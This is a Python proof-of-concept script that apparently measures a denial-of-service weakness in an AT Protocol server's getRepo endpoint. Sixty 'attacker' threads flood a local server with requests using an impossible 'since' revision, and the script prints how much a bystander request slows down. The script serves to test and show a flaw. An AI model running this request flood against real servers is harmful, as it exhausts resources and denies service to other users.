import sys, time, socket, threading, statistics
sys.path.insert(0, ".")
from raw import raw
PORT = 25830
C = "did:plc:cccccccccccccccccccccccc"
def timed(target):
    t = time.time()
    out, end, _ = raw(f"GET {target} HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n".encode(), port=PORT, timeout=120)
    return time.time() - t, out[:12]
stop = False; sent = [0]
def attacker():
    s = socket.create_connection(("127.0.0.1", PORT))
    # a revision later than any repo will ever have: no need to know the repo's own
    req = f"GET /xrpc/com.atproto.sync.getRepo?did={C}&since=bzzzzzzzzzzzz HTTP/1.1\r\nHost: a\r\n\r\n".encode()
    s.settimeout(120)
    try:
        while not stop:
            s.sendall(req); sent[0] += 1
            buf = b""
            while b"\r\n0\r\n\r\n" not in buf:
                b = s.recv(65536)
                if not b: return
                buf += b
    except Exception: pass
ths = [threading.Thread(target=attacker, daemon=True) for _ in range(60)]
t0 = time.time()
for t in ths: t.start()
time.sleep(1)
lat = [timed(f"/xrpc/com.atproto.sync.getLatestCommit?did={C}") for _ in range(12)]
dt = time.time() - t0
stop = True
print("60 connections, each asking for getRepo?since=bzzzzzzzzzzzz (119 bytes) as fast as it is answered:")
print("   they sent %d requests = %.0f kB in %.1fs" % (sent[0], sent[0] * 119 / 1000, dt))
ls = sorted(l[0] for l in lat)
print("   a bystander's getLatestCommit took: median %.0f ms, max %.0f ms (idle server: 0.1 ms); statuses %s" % (statistics.median(ls) * 1000, ls[-1] * 1000, set(l[1] for l in lat)))
